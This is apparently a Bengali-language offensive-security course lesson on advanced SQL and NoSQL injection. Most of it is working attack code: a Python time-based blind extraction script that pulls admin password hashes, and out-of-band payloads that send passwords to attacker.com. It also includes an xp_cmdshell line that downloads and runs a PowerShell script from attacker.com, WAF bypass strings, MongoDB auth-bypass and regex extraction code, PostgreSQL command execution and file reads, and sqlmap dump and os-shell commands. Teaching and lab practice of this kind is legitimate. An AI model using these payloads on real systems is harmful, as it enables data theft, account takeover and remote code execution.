# ক্লাস ১৪: Advanced SQL Injection — Blind, OOB ও NoSQL 💉

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** SQL basics, HTTP, Python

---

## 🎯 এই ক্লাসে যা শিখবেন

- Time-based Blind SQLi
- Out-of-Band (OOB) SQLi (DNS exfiltration)
- Second-order SQL Injection
- Stacked Queries ও Stored Procedures
- NoSQL Injection (MongoDB)
- SQLi Filter Bypass techniques

---

## ১. Time-Based Blind SQLi

```python
#!/usr/bin/env python3
# blind_sqli.py — time-based boolean extraction
import requests, time, string

TARGET = "https://target.com/login"
CHARSET = string.ascii_lowercase + string.digits + "_@."

def time_based_query(payload, threshold=3):
    """True হলে time বেশি না নিলে False"""
    try:
        start = time.time()
        requests.post(TARGET, data={"username": payload, "password": "x"}, timeout=10)
        elapsed = time.time() - start
        return elapsed >= threshold
    except: return False

def extract_data_time_based(sql_condition, max_length=50):
    """এক character এক character করে data বের করুন"""
    result = ""

    for pos in range(1, max_length + 1):
        found = False
        for char in CHARSET + string.ascii_uppercase:
            # যদি char মিলে → 5 second sleep
            payload = f"admin' AND IF(SUBSTRING(({sql_condition}),{pos},1)='{char}',SLEEP(5),0)-- -"

            if time_based_query(payload):
                result += char
                print(f"\r[+] Extracting: {result}", end="", flush=True)
                found = True
                break

        if not found:
            break  # string শেষ

    print()
    return result

# Database নাম বের করুন:
db_name = extract_data_time_based("SELECT database()")
print(f"[+] Database: {db_name}")

# Tables বের করুন:
tables = extract_data_time_based(
    f"SELECT GROUP_CONCAT(table_name) FROM information_schema.tables "
    f"WHERE table_schema='{db_name}'"
)
print(f"[+] Tables: {tables}")

# Admin password hash:
admin_hash = extract_data_time_based(
    "SELECT password FROM users WHERE username='admin' LIMIT 1"
)
print(f"[+] Admin hash: {admin_hash}")
```

---

## ২. Out-of-Band (OOB) SQLi — DNS Exfiltration

```sql
-- MySQL: load_file() + UNC path দিয়ে DNS request
-- (Windows MySQL এ কাজ করে)
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT password FROM users LIMIT 1), '.attacker.com\\x'))

-- PostgreSQL: copy to/from + DNS
COPY (SELECT password FROM users LIMIT 1) TO '/tmp/oob'

-- SQL Server — xp_dirtree:
'; EXEC master..xp_dirtree '\\attacker.com\share'--
-- অথবা:
'; EXEC master..xp_cmdshell 'nslookup attacker.com'--

-- Oracle: UTL_HTTP:
SELECT UTL_HTTP.request('http://attacker.com/?data='||
  (SELECT password FROM users WHERE rownum=1))
FROM dual--
```

```python
# OOB SQLi data receive করুন (Burp Collaborator বা interactsh):
# interactsh-client → আপনাকে একটি unique domain দেবে
# সব DNS/HTTP request log করবে

# interactsh setup:
# go install -v github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest
# interactsh-client -server oast.fun

# সেই domain এ SQL:
payload = f"'; SELECT LOAD_FILE('\\\\{extracted_data}.{my_collaborator_domain}\\x')--"
```

---

## ৩. Second-Order SQL Injection

```python
# Input sanitize করে save → পরে unsanitize state তে use → INJECT!

# ─── Step 1: Register username এ payload রাখুন ───────────
requests.post("/register", data={
    "username": "admin'-- -",  # store হবে DB তে
    "password": "password123"
})

# ─── Step 2: Password change ──────────────────────────────
# Server code:
# UPDATE users SET password = 'newpass' WHERE username = '<username from session>'
# username = "admin'-- -"
# Query becomes:
# UPDATE users SET password = 'newpass' WHERE username = 'admin'-- -'
# → admin এর password বদলে যাবে! (আপনি admin হয়ে গেলেন)

requests.post("/change_password", data={
    "new_password": "hacked123"
}, cookies={"session": "your_session"})

# চেক করুন admin login হয় কি:
r = requests.post("/login", data={"username": "admin", "password": "hacked123"})
```

---

## ৪. Filter Bypass Techniques

```sql
-- ─── WAF/Filter Bypass ────────────────────────────────────

-- Space bypass:
SELECT/*comment*/password/**/FROM/**/users

-- Case bypass:
SeLeCt PaSsWoRd FrOm UsErS

-- Encoding:
-- URL encode: %27 = '
-- Double URL: %2527 = '
-- Unicode: ʼ (Unicode apostrophe)

-- Keyword bypass:
-- UNION blocked → UNiOn, UN/**/ION, UNUNIONION
SELE/**/CT → SELECT
UN/**/ ION → UNION

-- Quote bypass (single quote filtered):
-- String হিসেবে hex ব্যবহার করুন:
WHERE username = 0x61646d696e  -- 'admin' in hex

-- Alternative functions:
-- SUBSTRING blocked → MID(), SUBSTR()
-- SLEEP blocked → BENCHMARK(10000000, MD5('x'))
-- GROUP_CONCAT blocked → JSON_ARRAYAGG()
-- IF blocked → CASE WHEN ... THEN ... END

-- Second encoding:
-- Input: 1' OR '1'='1
-- Double URL: 1%2527%20OR%20%25271%2527%253D%25271
```

---

## ৫. SQL Server — RCE via xp_cmdshell

```sql
-- SQL Server তে RCE (যদি admin privileges থাকে):

-- xp_cmdshell enable করুন:
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

-- Command execute করুন:
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'powershell -c "IEX(New-Object Net.WebClient).DownloadString(''http://attacker.com/shell.ps1'')"';

-- SQLMap দিয়ে automate করুন:
-- sqlmap -u "URL" --dbms=mssql --os-shell
```

---

## ৬. NoSQL Injection — MongoDB

```python
# MongoDB — JSON query injection

# ─── Classic MongoDB Injection ───────────────────────────
# Normal query: {username: "alice", password: "pass"}
# Attack: bypass password check

requests.post("/login", json={
    "username": "admin",
    "password": {"$ne": ""}  # $ne = not equal → always true!
})

# ─── Operator Injection ────────────────────────────────────
# $gt, $lt, $regex, $where

# Regex injection — extract char by char:
def extract_password_mongo(url, username, max_len=32):
    result = ""
    charset = "abcdefghijklmnopqrstuvwxyz0123456789!@#$%"

    for pos in range(max_len):
        for char in charset:
            pattern = "^" + re.escape(result) + char
            r = requests.post(url, json={
                "username": username,
                "password": {"$regex": pattern}
            })
            if "success" in r.text.lower():
                result += char
                print(f"\r[+] Password: {result}", end="")
                break
        else:
            break

    return result

# ─── $where Injection (JavaScript) ────────────────────────
requests.post("/search", json={
    "query": {"$where": "this.username == 'admin' && sleep(5000)"}
})
# Server side: this.username expression → JS code execute!

# ─── nosqlmap tool ────────────────────────────────────────
# python nosqlmap.py
# github.com/codingo/NoSQLMap
```

---

## ৭. PostgreSQL — Advanced

```sql
-- PostgreSQL COPY → RCE:
COPY (SELECT '') TO PROGRAM 'id > /tmp/output'
-- অথবা:
CREATE TABLE cmd_output (output text);
COPY cmd_output FROM PROGRAM 'whoami';
SELECT * FROM cmd_output;

-- Large Object (lo_import) → File Read:
SELECT lo_import('/etc/passwd');  -- OID পাওয়া যাবে
SELECT lo_get(OID);

-- pg_read_file:
SELECT pg_read_file('/etc/passwd');  -- superuser প্রয়োজন
```

---

## ৮. SQLMap Advanced Usage

```bash
# SQLMap — সবচেয়ে শক্তিশালী SQLi tool

# Basic:
sqlmap -u "https://target.com/page?id=1" --dbs

# POST request:
sqlmap -u "https://target.com/login" --data="user=admin&pass=123" -p user

# Cookie based:
sqlmap -u "https://target.com/dashboard" --cookie="session=abc" -p session

# Burp request file:
sqlmap -r request.txt -p id --level=5 --risk=3

# Specific database:
sqlmap -u URL --dbms=postgresql

# Dump table:
sqlmap -u URL -D database_name -T users --dump

# OS shell:
sqlmap -u URL --os-shell

# Filter bypass:
sqlmap -u URL --tamper=space2comment,between,randomcase

# WAF detection:
sqlmap -u URL --identify-waf

# ─── Custom Tamper Script ─────────────────────────────────
# tampers/custom_waf.py
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

def tamper(payload, **kwargs):
    """Replace space with /**/ and add random comments"""
    payload = payload.replace(" ", "/**/")
    return payload
```

---

## ✅ চেকলিস্ট

- [ ] Time-based blind SQLi exploit script লিখেছি
- [ ] OOB SQLi DNS exfiltration বুঝি
- [ ] Second-order SQLi বুঝি ও exploit করেছি
- [ ] WAF bypass technique জানি (কমপক্ষে ৩টি)
- [ ] xp_cmdshell দিয়ে RCE করেছি (MSSQL)
- [ ] MongoDB $ne injection bypass করেছি
- [ ] SQLMap tamper script লিখেছি
- [ ] PortSwigger SQLi labs সম্পন্ন করেছি

---

[⬅️ Class 13: GraphQL](class-13.md) | [🏠 হোম](README.md) | [➡️ Class 15: Race Conditions & Business Logic](class-15.md)
